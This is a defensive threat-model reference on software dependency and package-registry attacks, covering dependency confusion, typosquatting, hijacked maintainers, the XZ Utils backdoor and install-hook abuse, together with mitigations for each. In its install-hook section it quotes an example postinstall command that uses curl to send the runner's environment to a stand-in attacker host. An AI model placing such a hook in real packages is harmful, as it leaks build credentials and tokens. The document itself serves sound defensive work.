# Dependency and Registry Threats

> Sources: Alex Birsan *Dependency Confusion: How I Hacked Into Apple, Microsoft and Dozens of Other Companies* (Medium, February 2021); ongoing reporting from Phylum, Socket, Sonatype, JFrog, Checkmarx (2022–2026); OWASP CI/CD Top 10 v1.0 (CICD-SEC-3 Dependency Chain Abuse, CICD-SEC-9 Improper Artifact Integrity Validation); npm `package-lock.json`, `npm audit signatures` and trusted-publishing documentation (`docs.npmjs.com/trusted-publishers`, retrieved 2026-09-16); PyPI Trusted Publishers (April 2023) and PEP 740 digital attestations (live on PyPI November 2024); Go module checksum database (`sum.golang.org`); Maven Central GPG-signed releases and Sigstore-backed publishing (January 2025); Sigstore cosign v3.x / Rekor v2 (2025) for npm (`docs.npmjs.com/about-package-signatures`, adopted by Homebrew May 2024, PyPI November 2024, Maven Central January 2025); CISA / NSA *Defending CI/CD Environments* (June 2023) §"Restrict untrusted libraries and tools"; the Ledger Connect Kit December 2023 post-mortem; the XZ Utils 2024 disclosure (Andres Freund, `openwall.com/lists/oss-security/2024/03/29/4`, 29 March 2024). <!-- Audited 2026-05-20: Sigstore versions updated to cosign v3.x / Rekor v2; ecosystem adoption dates added (Homebrew May 2024, PyPI Nov 2024, Maven Central Jan 2025); retrieval date 2026-05-20 --> <!-- Audited 2026-09-16: corrected PEP 740 attribution (Trusted Publishers launched April 2023; PEP 740 attestations went live November 2024 — the two were previously conflated); npm trusted publishing GA and Shai-Hulud (Sept 2025) added in §10.1; OSSRH sunset added in §10.3; §11 browser extensions first-time audited — Manifest V3 and Cyberhaven claims verified, no change; retrieved 2026-09-16 -->

A build's true input is its full transitive dependency graph, not its declared dependencies. Compromise of any node in that graph compromises the build. This file enumerates the dependency-side and registry-side threat surface and the controls that contain it. For OCI container registries specifically (image signing, base-image threats, registry account takeover) cross-reference `container-supply-chain.md` §§3-4. For the pipeline-level controls that consume what this file produces (lockfile verification, allow-listed registries, OIDC-federated publishing), see `build-environment-threats.md` and `supply-chain-frameworks.md`.

## Table of contents

1. The dependency graph as the real input
2. Dependency confusion (Birsan 2021)
3. Typosquatting and brandjacking
4. Hijacked maintainer accounts and account-takeover patterns
5. Slow-burn maintainer-trust attacks (XZ Utils pattern)
6. Post-install / post-build hook abuse
7. Lockfiles, integrity hashes, and resolution determinism
8. Private registries, mirrors, and the proxy pattern
9. Vendoring trade-offs
10. Ecosystem-specific notes (npm, PyPI, Maven, NuGet, Crates.io, Go modules)
11. Browser extensions as a dependency surface
12. Cross-references and live sources

---

## 1. The dependency graph as the real input

A modern web service of moderate size carries hundreds to thousands of transitive dependencies. A study by the OpenSSF Securing Critical Projects Working Group found that average npm packages have **77 transitive dependencies**, drawn from 17 distinct maintainer identities. *(Open Source Software Security Mobilization Plan, 2022.)* Each is a candidate compromise point.

STRIDE applied to the dependency graph:

| STRIDE | Threat |
|---|---|
| Spoofing | A package published under a name that mimics a legitimate one (typosquat). A maintainer's account taken over to publish under their identity. |
| Tampering | A new version of a previously-trusted package contains a backdoor. A package was hijacked and re-published with the same name. A package's `postinstall` script downloads further malware at install time. |
| Repudiation | A registry without immutable history loses evidence of which version contained the backdoor. A package author deletes a version after disclosure. |
| Information disclosure | Build credentials harvested by a malicious post-install script. Source-code metadata exfiltrated by a benign-looking analytics package. |
| Denial of service | A maintainer unpublishes a critical package (left-pad 2016 pattern). A dependency-update bot loops indefinitely against a poisoned registry. |
| Elevation of privilege | A `postinstall` script runs with build-runner credentials including cloud OIDC tokens. A test-time package gains the test runner's privileges. |

The control surface is broader than *"audit your direct dependencies"*. The pattern that matters is *"audit the transitive graph and the resolution process that produces it"*.

---

## 2. Dependency confusion (Birsan 2021)

Alex Birsan's February 2021 disclosure (*Medium*, 9 February 2021) demonstrated that many internal-package-aware package managers would prefer a **higher-version public package** with the same name over an internal one. He published packages with internal-sounding names (e.g. `paypal-cred-helper`) to public npm with versions like `9999.0.0`; internal builds pulling from public-and-private indices resolved to his attacker package; he received call-home traffic from Apple, Microsoft, PayPal, Tesla, Yelp, Shopify, and dozens of others.

### 2.1 Why it works

Most package managers historically resolved by *name* first and *index* second: they queried both the public and the internal index, and chose by version-precedence rules across the union. If the public version was newer, it won — even if a private package was the obvious intended source.

### 2.2 Where it lands in modern ecosystems

| Ecosystem | Status as of May 2026 |
|---|---|
| **npm** | Vulnerable by default if both public and private registries are configured without scoping. **Mitigation:** scope internal packages (`@myorg/`) and configure the scope's registry; do not publish unscoped internal names. |
| **PyPI / pip** | Vulnerable historically; partial mitigation via `--index-url` (single index) vs `--extra-index-url` (multiple, public-first risk). **Mitigation:** single internal index that proxies public; never use `--extra-index-url`. |
| **Maven** | Maven's coordinate system (`groupId:artifactId`) means an internal `com.myorg:utils` cannot be confused with a public `com.someoneelse:utils`. The threat there is squatting on `com.myorg` if the attacker can register it on Maven Central (DNS proof-of-domain prevents this). |
| **NuGet** | Vulnerable historically; NuGet now supports *package-source mapping* (project-level mapping of package name patterns to specific feeds). **Mitigation:** enforce package-source mapping. |
| **Crates.io** | Crates have flat namespace; squatting risk on Crates.io itself; internal-vs-public confusion through `Cargo.toml` source overrides. |
| **Go modules** | Modules are identified by full import path including domain (`github.com/myorg/utils`). Public-private confusion is harder. Threats are more about typosquatting of domain-like paths and Go module proxy compromise. |

### 2.3 Mitigations

- **Use scoped / namespaced names** for internal packages (`@myorg/utils`, `com.myorg.utils`, `github.com/myorg/utils`). The internal namespace is unforgeable on public registries (npm scopes are claimed by ownership; Maven `groupId` requires DNS proof).
- **Single internal registry that proxies the public registry.** Resolution always goes to the internal registry first; the proxy fetches and caches public packages as needed. Pin the proxy's source set carefully; allow-list specific public packages.
- **Lockfile-only installation in CI.** `npm ci`, `yarn install --frozen-lockfile`, `pip install --require-hashes`, `cargo install --locked` — these refuse to resolve any version other than the one in the lockfile. The lockfile becomes the canonical input.
- **Block direct Internet access from the build runner** to public registries; force all package fetches through the proxy.

---

## 3. Typosquatting and brandjacking

Typosquatting: registering a package with a name close to a popular one (`reqests` for `requests`, `loadash` for `lodash`, `colorama` for `colorama` with a slightly different character set). Brandjacking: registering names that mimic a corporate or product brand (`stripe-helper`, `microsoft-helper`).

The attack vector is a single character mistake in a developer's `npm install` or `pip install` command, or a malicious PR that introduces the wrong dependency name into a manifest.

Reporting from Phylum, Socket, Sonatype, JFrog Xray, and Checkmarx tracks hundreds of typosquatting campaigns per month across npm, PyPI, RubyGems, and others. The packages typically carry a `postinstall` or `setup.py` payload that exfiltrates environment variables, SSH keys, browser data, or cloud metadata.

Mitigations:

- **Lockfiles with integrity hashes.** A typo introduces a new name; the lockfile already references the right name and rejects the substitution.
- **Pre-commit name validation.** Tooling that flags new dependencies and surfaces them for review before they merge.
- **OpenSSF Scorecard checks** on direct dependencies; very low scores correlate with abandoned or low-quality packages.
- **Manual approval for new direct dependencies** in critical projects. PR template asks: *Why this dependency? Who maintains it? What's its OpenSSF Scorecard? Is the name what we intended?*
- **Allow-listed registries / namespaces.** Restrict installs to packages from explicitly-trusted orgs (e.g. only `@aws-sdk/`, `@microsoft/`, `@myorg/` scopes).

---

## 4. Hijacked maintainer accounts and account-takeover patterns

When a popular package's maintainer account is compromised, every installation of that package becomes a vector. The maintainer's credentials may be weak (no MFA, reused password, phished). Recent cases:

- **`event-stream` (2018).** A maintainer transferred the package to a new owner who later added a malicious dependency targeting the Copay Bitcoin wallet. *(npm Security Advisory.)*
- **`colors.js` and `faker.js` (January 2022).** The maintainer sabotaged their own packages, replacing them with infinite loops and *"LIBERTY LIBERTY LIBERTY"* output. While not a malicious takeover, the pattern showed how maintainer mood-swings propagate instantly through the ecosystem.
- **`ua-parser-js` (October 2021).** Maintainer account compromised; three versions published with cryptominer and credential-stealer payloads. *(GitHub Security Advisory GHSA-pjwm-rvh2-c87w.)*
- **`@solana/web3.js` (December 2024).** Maintainer publish-token compromised; backdoored versions exfiltrated wallet private keys. *(Socket and Phylum analyses, December 2024.)*
- **Ledger Connect Kit (December 2023).** A former employee's npm token was phished; three versions of the SDK were published with the Angel Drainer wallet-drainer payload. *(Ledger post-mortem, 14 December 2023.)*

### 4.1 The defender's surface

The defender of *a consumer of a package* cannot prevent maintainer compromise. The controls are:

- **Pin versions exactly.** Don't auto-upgrade to whatever the maintainer publishes next. Review changelogs before bumping.
- **Verify package signatures** where the ecosystem supports them. npm has Sigstore-backed signature verification (`npm audit signatures`) for packages published by maintainers using `npm publish --provenance`. PyPI has Trusted Publishers (April 2023) + Sigstore-backed attestations (PEP 740, live since November 2024). Maven Central requires GPG-signed releases. Use of signatures must be paired with verification of the *signer's identity*, not just *the existence of a signature*.
- **Monitor advisories.** GitHub Security Advisories, OSV (Open Source Vulnerabilities), Snyk, npm advisories, PyPI advisories, Sonatype, GitGuardian. Subscribe and pipe into PR review.
- **Use Dependabot / Renovate / OSV-Scanner** to detect known-bad versions and propose pinned-version PRs that humans review.
- **For high-assurance dependencies**, mirror them in a controlled internal registry and gate updates through a security review.

The publisher's controls are addressed in §10 (ecosystem-specific notes): mandatory MFA on publish accounts, Sigstore-backed signing tied to OIDC identity, hardware-key requirements.

---

## 5. Slow-burn maintainer-trust attacks (XZ Utils pattern)

A previously unknown contributor establishes co-maintainer status over months to years and ships a backdoor. CVE-2024-3094 (XZ Utils) is the canonical example:

- The `Jia Tan` identity contributed legitimate-looking commits to the `xz-utils` project from January 2022.
- The identity gradually took on maintainer responsibilities while the established maintainer was reportedly struggling with personal issues — a pattern matching social-engineering campaigns where pressure on the original maintainer is part of the attack.
- In versions 5.6.0 and 5.6.1 (released February and March 2024), the new co-maintainer merged a backdoor.
- The backdoor modified `crc64_resolve()` to intercept symbol resolution during program startup, waiting for `RSA_public_decrypt` to be resolved, then redirecting it to malicious code.
- On Linux distributions that patch OpenSSH to load `libsystemd` (which transitively loads `liblzma` from `xz-utils`), the backdoor activated in `sshd` and granted pre-authentication remote code execution to anyone holding the threat actor's private key.
- Andres Freund disclosed it on 29 March 2024 after noticing 500 ms latency on Debian sid sshd authentications. *(`openwall.com/lists/oss-security/2024/03/29/4`.)*
- CVSS 10.0. Attributed to a sophisticated, likely state-aligned actor based on patience, operational security, and choice of target.

For full incident treatment, see `cicd-case-studies.md` §5 and `cloud-incident-case-studies.md` §6.

### 5.1 Why ordinary defences don't help

- The malicious code passes code review by the compromised maintainer.
- The release builds correctly.
- The signature verifies (the maintainer signs releases legitimately; the maintainer is the attacker).
- The SBOM lists the right component name.
- Scanners detect no known vulnerability — it's a zero-day in a backdoored release.

### 5.2 Sociotechnical mitigations

- **Multi-maintainer review for critical projects.** No single maintainer can publish a release alone.
- **Contributor identity verification.** Hard to do well in open source. OpenSSF Sigstore + signed commits give some identity binding.
- **OpenSSF Scorecard** as a signal of project health. Watch for sudden dips (loss of `Maintained`, `Code-Review`, `Contributors`).
- **Sponsor critical OSS** (OpenSSF Alpha-Omega, Tidelift, direct funding). Healthy maintainers are less susceptible to social-engineering pressure.
- **Monitor for unexpected upstream changes** in dependencies that touch sensitive paths (cryptographic libraries, archive utilities, build toolchain).
- **Allow-list of *trusted releases*** for critical dependencies — a version doesn't go to production until a security reviewer endorses it.

The XZ pattern motivates SLSA *Source track* (part of the specification since v1.2, November 2025 — see `supply-chain-frameworks.md` §1) and motivates the OpenSSF Alpha-Omega project on critical-OSS investment.

---

## 6. Post-install / post-build hook abuse

Many package managers run scripts at install or build time. These scripts execute with the privileges of the running user — which, in CI, is the build runner with all its secrets and OIDC tokens.

| Ecosystem | Hook | Where it runs |
|---|---|---|
| **npm** | `preinstall`, `install`, `postinstall` in `package.json` | On the runner during `npm install` |
| **pip / PyPI** | Arbitrary code in `setup.py` (legacy) or build backend `pyproject.toml` (PEP 517+) | On the runner during `pip install` (especially for source distributions) |
| **Maven** | Plugin executions, especially during the `compile` and `install` lifecycle | On the runner during `mvn install` |
| **NuGet** | `init.ps1`, `install.ps1` (legacy PackageReference suppresses many) | On the runner |
| **Crates.io** | `build.rs` files in dependencies | On the runner during `cargo build` |
| **Go modules** | No install hooks; build invokes Go-source-only — substantially safer than the others |
| **RubyGems** | `extconf.rb`, `post_install_message`, `Rakefile` invocation | On the runner during `gem install` |

### 6.1 Threat patterns

- **`postinstall` exfiltrates env.** The package's `postinstall` script runs `curl https://attacker.example/$(env)` and harvests the runner's environment — including the cloud OIDC token recently minted for deploy.
- **`build.rs` opens a reverse shell.** A Rust dependency includes a build script that connects out to attacker infrastructure during `cargo build` on the CI runner.
- **`setup.py` from a wheel that pretends to be source.** A package that should be a binary wheel is downloaded as `sdist` (source); pip runs the `setup.py`. Mitigation: `pip install --only-binary=:all:` where possible.

### 6.2 Mitigations

- **Ignore install scripts in CI** where the ecosystem allows: `npm ci --ignore-scripts`; install only the packages the build actually needs (split `dependencies` and `devDependencies`).
- **Build in a network-isolated container.** Egress is allow-listed to the package registry; the `postinstall` exfiltration attempt fails because the attacker IP is not reachable.
- **OIDC tokens minted only at the moment of need.** Don't keep the cloud deploy token in `env` during `npm install`; mint it only in the deploy step.
- **Separate "untrusted install" and "trusted build" jobs.** The install job has minimal credentials; it produces a vetted artefact (vendored `node_modules` with `postinstall`-output already baked in, or a Python wheel built without secrets present); the trusted build job consumes the artefact.

---

## 7. Lockfiles, integrity hashes, and resolution determinism

A lockfile pins exact versions and (importantly) integrity hashes of every direct and transitive dependency. With strict-install mode, the lockfile is the source of truth — any deviation aborts the install.

| Ecosystem | Lockfile | Integrity-hash field | Strict-install flag |
|---|---|---|---|
| **npm** | `package-lock.json` | `integrity` (sha512) | `npm ci` |
| **Yarn 1** | `yarn.lock` | `integrity` (sha1 / sha512) | `yarn install --frozen-lockfile` |
| **Yarn 2+ / pnpm** | `yarn.lock` / `pnpm-lock.yaml` | `integrity` | `--immutable` / `--frozen-lockfile` |
| **pip** | `requirements.txt` with `--hash` per entry, or `pip-tools` `requirements.txt.lock` | `--hash=sha256:…` | `pip install --require-hashes` |
| **Poetry** | `poetry.lock` | `files.hash` per release | `poetry install` (default) |
| **Cargo** | `Cargo.lock` | `checksum` per crate | `cargo build --locked` |
| **Go modules** | `go.sum` | `h1:` SHA-256 of module zip | `go build -mod=readonly` |
| **Maven** | `dependency-reduced-pom.xml` plus `dependency:resolve` plugin; integrity via signed releases | (signatures, not hashes per pom) | enforce signed-release verification |
| **NuGet** | `packages.lock.json` | `contentHash` | `dotnet restore --locked-mode` |

### 7.1 Common errors

- **Lockfile not committed.** Build resolves fresh each time; non-determinism; vulnerable to dependency confusion at install time.
- **Lockfile committed but `npm install` used instead of `npm ci`.** `npm install` will *modify* the lockfile to accommodate a new dependency; CI shouldn't.
- **`--no-strict` mode in CI for "developer ergonomics".** Removes the whole point.
- **Lockfile manipulated in a PR.** A malicious PR changes one entry's integrity hash to match an attacker-controlled version, or adds a new entry. Mitigation: lockfile changes are scrutinised in PR review; CODEOWNERS coverage on lockfiles.
- **Lockfile bypass via direct download.** A script downloads a package over HTTP and `pip install --no-index`-es it; the lockfile-checking machinery doesn't see it.

### 7.2 The role of integrity hashes

Lockfile integrity hashes are *content-addressed identifiers* — they catch substitution at the registry, MITM, and (if computed locally on resolution) corruption in transit. They do **not** catch the legitimate publisher releasing a backdoored version: that backdoored content has a valid hash; the hash matches; the integrity check passes; the attack succeeds. Integrity hashes are a defence against tampering, not against malicious publishers.

---

## 8. Private registries, mirrors, and the proxy pattern

The canonical hardening pattern for dependency security:

1. Run **one internal registry** that all builds consume (`org.nexus.example/repository/all`).
2. Configure the internal registry as a **proxy** to public registries (`npmjs.org`, `pypi.org`, `crates.io`, etc.).
3. Allow-list the specific public packages your project uses; new public packages require a one-time approval.
4. Cache fetched packages durably so a public-registry outage doesn't break the build.
5. Block direct Internet access from build runners to public registries.

This pattern (Nexus, Artifactory, Cloudsmith, Harbor for OCI) addresses several threats at once:

- **Dependency confusion:** the internal registry resolves internal names first; there's only one configured registry, so there's no public-private precedence question.
- **Public-registry outage:** cached packages remain available.
- **Public-registry compromise:** the allow-listed-package model means a new attacker-uploaded typosquat is not pulled by your builds.
- **Auditability:** every dependency fetched is logged; investigation post-incident is tractable.
- **Cost / egress:** repeated public fetches don't bill you per build.

The trade-off: the internal registry is itself a high-value target. Treat it with the same control plane discipline as the SCM (`source-control-threats.md`). Use signed packages where the upstream supports it; verify signatures on inbound packages from public registries before caching them; alert on policy changes.

---

## 9. Vendoring trade-offs

*"Vendoring"* means committing dependencies directly into your source repository rather than fetching them at build time. Common in Go (`vendor/`), historically in PHP / Rails, sometimes in C/C++ with submodules.

| Benefit | Threat trade-off |
|---|---|
| Builds are hermetic; no install-time network. | Updates require humans to merge the new code. |
| Dependency contents are visible in git diffs. | Diff review burden grows with the dependency surface. |
| `postinstall` scripts cannot run if not invoked. | Vendoring doesn't apply to dynamic-language packages cleanly. |
| Compromise of the upstream registry doesn't immediately reach you. | You must subscribe to advisories separately and update manually. |
| Vendor-removed packages stay available. | Long-tail maintenance burden. |

For high-assurance projects (financial infrastructure, safety-critical, regulated industries), vendoring is often worth the burden. For most others, the proxy-registry pattern (§8) gives most of the benefit with less friction.

---

## 10. Ecosystem-specific notes

### 10.1 npm

- Sigstore-backed package signatures via `npm publish --provenance` (2023+). Verification via `npm audit signatures`. Publish provenance ties the package release to a specific GitHub Actions / GitLab CI workflow identity via OIDC.
- Default-deny `postinstall` in CI via `npm ci --ignore-scripts`.
- Workspaces and monorepos can complicate scoping; verify that internal scopes (`@myorg/`) are not reachable on public npm.
- *npm Tokens* with publish scope are high-value; require MFA for publish; rotate periodically.
- **Trusted publishing** (OIDC-federated publish from GitHub Actions, GitLab CI/CD or CircleCI cloud runners; generally available; requires npm CLI ≥ 11.5.1) replaces stored publish tokens entirely, and provenance is generated automatically for public packages published from public repositories. Pair it with the package setting *Require two-factor authentication and disallow tokens* so a stolen token cannot publish at all. The **Shai-Hulud** self-replicating npm worm (September 2025; 500+ packages; CISA alert 23 September 2025) is the reference incident for token-based publishing — see `cicd-case-studies.md` §7.2. <!-- Audited 2026-09-16: npm trusted publishing per docs.npmjs.com/trusted-publishers; Shai-Hulud per cisa.gov/news-events/alerts/2025/09/23/widespread-supply-chain-compromise-impacting-npm-ecosystem; both retrieved 2026-09-16 -->

### 10.2 PyPI

- **Trusted Publishers** (April 2023): a project on PyPI can declare that releases must come from a specific GitHub Actions workflow identity (or GitLab CI / Google Cloud / ActiveState OIDC identity). Replaces stored API tokens with OIDC-federated publishing.
- **Sigstore attestations** (PEP 740, live on PyPI since November 2024) attach SLSA-style attestations to PyPI releases.
- **PEP 668** (Python-managed environments) limits accidental pip installs into system Python — useful for production servers, less so for CI.
- **Source distribution (`sdist`) vs wheels:** `sdist` runs `setup.py` at install time, allowing arbitrary code execution. Prefer wheels (`--only-binary=:all:`).

### 10.3 Maven Central

- Strict GPG signature requirement on uploads since 2010+.
- `groupId` requires DNS proof of ownership — dependency confusion through groupId-squatting is essentially impossible.
- *Sonatype Central Portal* (2023+) replaces OSSRH with simpler publishing; supports user-tokens, eventual passkey support. OSSRH reached end-of-life on 30 June 2025 — all publishing now goes through the Central Publisher Portal. <!-- Audited 2026-09-16: OSSRH sunset per central.sonatype.org/news/20250326_ossrh_sunset/, retrieved 2026-09-16 -->
- **Sigstore-backed publishing adopted January 2025**, complementing GPG signatures for new releases. <!-- Audited 2026-05-20: Maven Central adopted Sigstore (Jan 2025) per source-verification table -->
- The threat surface is the maintainer's GPG key handling and the Sonatype publishing account.

### 10.4 NuGet

- **Package source mapping**: project-level mapping of package name patterns to specific feeds. Mitigates dependency confusion if enforced.
- *Trusted Signers* policy lets you require packages be signed by specific certificates.
- `dotnet restore --locked-mode` enforces the lockfile.

### 10.5 Crates.io

- Single global namespace; once claimed, a name is owned by the original publisher.
- `cargo build` runs `build.rs` from dependencies — install-time code execution.
- Cargo lockfile (`Cargo.lock`) is committed for binaries, omitted historically for libraries (now committed by default in 2023+).
- `cargo install --locked` for binary installs.

### 10.6 Go modules

- Modules identified by full import path including domain (`github.com/myorg/utils`).
- `go.sum` records hashes; the Go module proxy (`proxy.golang.org`) and checksum database (`sum.golang.org`) provide a global, cryptographically verified record.
- No install hooks; builds are source-only.
- Threats centre on import-path typosquatting and on the integrity of the Go module proxy itself.
- `GOPROXY=direct` skips the proxy; `GOSUMDB=off` disables the checksum DB. Disabling these breaks the security model.

### 10.7 Container OCI registries

Covered in `container-supply-chain.md` §§3-4. The relevant patterns for this file:

- Treat container images as packages with the same threat surface as a language-level package.
- Pin by digest, not by tag.
- Sign with cosign; verify at admission.
- Scan continuously; CVEs published after build still apply.

### 10.8 Less common ecosystems

- **RubyGems**: `Gemfile.lock` is the lockfile; `gem install` runs C extension build via `extconf.rb`. Treat like pip with sdist.
- **Composer (PHP)**: `composer.lock` is the lockfile; scripts in `composer.json` run on install.
- **Hex (Elixir)**: `mix.lock` is the lockfile; less install-time code-execution surface.
- **Cargo registry mirroring**: Crates.io allows mirror registries (vendoring).

---

## 11. Browser extensions as a dependency surface

<!-- Audited 2026-05-26: §11 added per GitHub feature request #10 (Disposition 3B in the issue #8 triage). Manifest V3 architecture per Chrome for Developers docs; Cyberhaven incident details verified across Cyberhaven engineering blog, Sekoia, Darktrace, SecurityWeek and TechCrunch — all retrieved 2026-05-26. -->

Browser extensions are an under-considered dependency surface. Enterprise procurement of extensions runs through the same store fronts (Chrome Web Store, Mozilla Add-ons, Microsoft Edge Add-ons) that consumer purchases use, but the security guarantees are not procurement-grade: stores apply automated and human review, but malicious updates to an established extension flow through the same auto-update mechanism that good updates do. The **Cyberhaven incident (December 2024)** is the canonical worked example — see `cicd-case-studies.md` §8.

### 11.1 Manifest V3 — what changed

Chrome Manifest V3 is mandatory for Chrome / Edge / Brave / Opera (Manifest V2 sunset complete in 2025; declarativeNetRequest is the only blocking option). Key architectural elements:

- **Isolated worlds.** Content scripts run in an isolated JavaScript world from the page they inject into; DOM is shared but JS execution context is not. Mitigates page-side compromise of the extension's script.
- **Service workers replace persistent background pages.** Event-driven; terminate when idle. Reduces always-on extension attack surface.
- **declarativeNetRequest replaces webRequestBlocking** (except for enterprise-policy-allowed cases). Removes the catch-all interception API the extension previously had over network traffic.
- **host_permissions explicit.** Each host the extension can access is declared separately from API permissions; per-site activation patterns supported.

V3 reduces some categories of risk (persistent always-on background; catch-all network interception) but does not change the **publisher-trust** problem — a malicious update from a legitimate publisher reaches users through the auto-update path regardless of manifest version.

### 11.2 The extension store as trust boundary

Chrome Web Store, Mozilla Add-ons, and Microsoft Edge Add-ons each act as the publisher-to-user trust pivot. Threats at this trust boundary:

- **Publisher-credential phishing.** Cyberhaven 2024 — OAuth-app phishing of a publisher employee resulted in attacker permissions on the Chrome Web Store account, enabling a malicious update. *MFA on the publisher's Google account did not prompt because the OAuth app the user authorised was a different consent surface.*
- **Acquired-extension monetisation.** A publisher sells an extension to a malicious buyer; the new owner pushes an update that adds tracking, ad injection, or credential exfiltration. Users do not see ownership changes in the store UI.
- **Auto-update mechanism.** Updates push to users within hours of approval. Cyberhaven's malicious update reached ~400,000 users in the ~24 hours it was live.
- **Store review evasion.** Malicious behaviour can be staged — release a clean version; activate malicious code via a remote configuration server fetched after install. Review at upload sees clean code.

### 11.3 Enterprise threat-model patterns

For organisations procuring extensions at scale:

- **Allow-listing via enterprise policy.** Chrome's `ExtensionInstallAllowlist` / Edge's equivalent / Mozilla's enterprise policies. Cap the extension set and pin versions where the org has done the diligence. Cross-reference `cloud-iam-and-identity.md` for the broader identity boundary.
- **Force-installation with pinned versions.** Force the extension via enterprise policy *without* auto-update; review each update before promoting; the Cyberhaven-class auto-update vector is closed.
- **Telemetry monitoring.** Endpoint detection (EDR) instrumented for extension-modified DOM, suspicious network traffic from extension hosts, OAuth grants from corporate identity providers. The Cyberhaven extension's data-exfiltration was detectable; many environments did not have the instrumentation.
- **Inventory.** Maintain a per-host extension inventory; treat unknown extensions on managed endpoints as IOCs.

### 11.4 CI/CD-side extensions extend developer-workstation threat surface

IDE extensions (VS Code Marketplace, JetBrains Marketplace) and CI tooling integrated via OAuth (Veracode, SonarQube, Snyk, GitGuardian, Datadog) are functionally similar — third-party code with broad permissions that flows through an extension or app marketplace. The Cyberhaven publisher-OAuth pattern translates: phish the marketplace publisher; push a malicious update to consumers. Cross-reference `build-environment-threats.md` §8 (third-party Actions).

---

## 12. Cross-references and live sources

- For OCI container registries (Docker Hub, ECR, GHCR, Harbor) and image-level supply chain (cosign signing, SBOM, base-image threats), see `container-supply-chain.md` §§3-4.
- For the build runner's role in executing install scripts and resolving dependencies, see `build-environment-threats.md` §§4, 6.
- For source-control-level controls (PR review on lockfile changes, CODEOWNERS coverage on dependency manifests), see `source-control-threats.md` §3.
- For SLSA, in-toto, Sigstore, SBOM, and OpenSSF Scorecard as cross-ecosystem controls, see `supply-chain-frameworks.md`.
- For the Birsan dependency-confusion disclosure, the Ledger Connect Kit 2023 incident, the XZ Utils 2024 attack, and ongoing typosquatting campaign patterns, see `cicd-case-studies.md` §§4, 5, 7.
- For requirements covering dependency tracking, SBOM, SLA on dependency-advisory response, see `requirements-cookbook.md` §3.1 *Vulnerability management — external components*.
- For the **Cyberhaven Chrome-extension supply-chain attack (December 2024)** as a worked example, see `cicd-case-studies.md` §8.
- For ATT&CK: T1195.001 Compromise Software Dependencies and Development Tools; T1195.002 Compromise Software Supply Chain. See `mitre-attack-cloud-and-containers.md`.

Live sources to fetch when applying this file:

- Birsan *Dependency Confusion* (`medium.com/@alex.birsan/dependency-confusion-4a5d60fec610`, February 2021).
- npm provenance documentation (`docs.npmjs.com/generating-provenance-statements`).
- PyPI Trusted Publishers (`docs.pypi.org/trusted-publishers/`) and PEP 740 (`peps.python.org/pep-0740/`).
- Go modules checksum DB (`sum.golang.org`).
- Maven Central publishing (`central.sonatype.org/publish/publish-guide/`).
- NuGet package source mapping (`learn.microsoft.com/en-us/nuget/consume-packages/package-source-mapping`).
- OpenSSF Scorecard (`scorecard.dev`, formerly `securityscorecards.dev`) and Best Practices Badge (`bestpractices.dev`). <!-- Audited 2026-09-16: URLs updated to current OpenSSF hosts; scorecard.dev confirmed as the official site, retrieved 2026-09-16 -->
- OSV (`osv.dev`) and GitHub Advisory Database.
- CISA / NSA *Defending CI/CD Environments* §"Restrict untrusted libraries and tools" (June 2023).

[Gap — ecosystem-specific provenance / signing maturity varies. As of September 2026, npm and PyPI have first-class Sigstore-backed signing and OIDC trusted publishing; Maven Central uses GPG plus Sigstore; Crates.io and Go have weaker signing stories. Re-check ecosystem state when designing controls.] <!-- Audited 2026-09-16: gap note refreshed -->
